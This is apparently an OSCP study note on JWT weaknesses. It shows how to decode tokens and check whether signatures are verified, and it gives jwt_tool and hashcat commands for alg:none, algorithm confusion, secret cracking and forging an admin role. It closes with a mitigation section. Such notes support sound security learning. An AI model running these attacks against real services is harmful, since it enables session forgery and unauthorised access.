---
lang: en
title: "JWT: what the signature protects, and what it does not"
date: 2026-12-27 13:30:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, jwt, authentication]
description: "Decode a token without a tool, test whether the signature is checked, and attack a weak secret."
---

## When to use this

When a cookie or an `Authorization` header contains three blocks separated by dots, the first starting with `eyJ`.

## Quick commands

Read the content. No key is needed:

```bash
TOKEN='<JWT>'
python3 - "$TOKEN" <<'PY'
import sys, base64
for part in sys.argv[1].split('.')[:2]:
    print(base64.urlsafe_b64decode(part + '=' * (-len(part) % 4)).decode())
PY
```

Check whether the signature is really verified, by damaging it:

```bash
curl -s -H "Authorization: Bearer $TOKEN" http://10.10.10.10/api/me
curl -s -H "Authorization: Bearer ${TOKEN%?????}AAAAA" http://10.10.10.10/api/me
```

If both responses are the same, the server does not check anything: change the content freely. Otherwise, test the three classic errors:

```bash
python3 jwt_tool.py "$TOKEN" -X a
hashcat -m 16500 token.txt /usr/share/wordlists/rockyou.txt
python3 jwt_tool.py "$TOKEN" -X k -pk public.pem
```

## How it works

A token has a header (which algorithm), a content (who you are, until when) and a signature. The signature prevents **changes**. It does not hide anything: the content can be read by everyone.

| Error | What the server does wrong | Condition |
|---|---|---|
| `alg: none` | accepts a token without a signature | old or misused library |
| weak secret | signs with a word from a dictionary | algorithm HS256, HS384 or HS512 |
| algorithm confusion | uses the public key as an HMAC secret | RS256 expected, algorithm not imposed |
| `kid` | uses this field in a path or a query without checking it | field present |
| `jku`, `x5u` | fetches the key from the given address | field accepted |

### The weak secret

With HS256, the same key signs and verifies. It can be tested offline, without sending anything to the server. Once found, sign a modified token:

```bash
python3 jwt_tool.py "$TOKEN" -S hs256 -p '<SECRET>' -I -pc role -pv admin
```

### Algorithm confusion

With RS256, the server verifies with a **public** key. If it lets the token choose the algorithm, a token in HS256 will be verified with this public key as the secret, and you know it. It must be identical to the byte, including the final line break.

### What the signature does not say

A perfectly signed token remains valid even if the server forgets to ask **the right question**. Change an identifier in the address, not in the token: if `/api/users/2` answers with user 1's token, the flaw is an access control one, and it is the most common.

## Common mistakes

- **Decoding with `base64 -d`.** Tokens use another alphabet and no padding. The output is cut or refused.
- **Forgetting the expiry.** A refused token may simply be too old (`exp`).
- **Attacking an RS256 secret with a dictionary.** There is none.
- **Pasting a client's token into a website.** It is an active session. Decode locally.

## Detection and mitigation

- Impose the algorithm in the code, and never read it from the token.
- Use a random secret of at least 32 bytes, or a key pair, and plan its rotation.
- Check `exp`, `iss` and `aud`, and keep lifetimes short. Plan for revocation.
- Ignore `jku` and `x5u`, and look up `kid` in a fixed list.
- Alert on tokens with `alg: none`, and on bursts of invalid signatures.

## References

- [RFC 8725: JWT best practices](https://www.rfc-editor.org/rfc/rfc8725)
- [PortSwigger: JWT attacks](https://portswigger.net/web-security/jwt)
- [jwt_tool](https://github.com/ticarpi/jwt_tool)
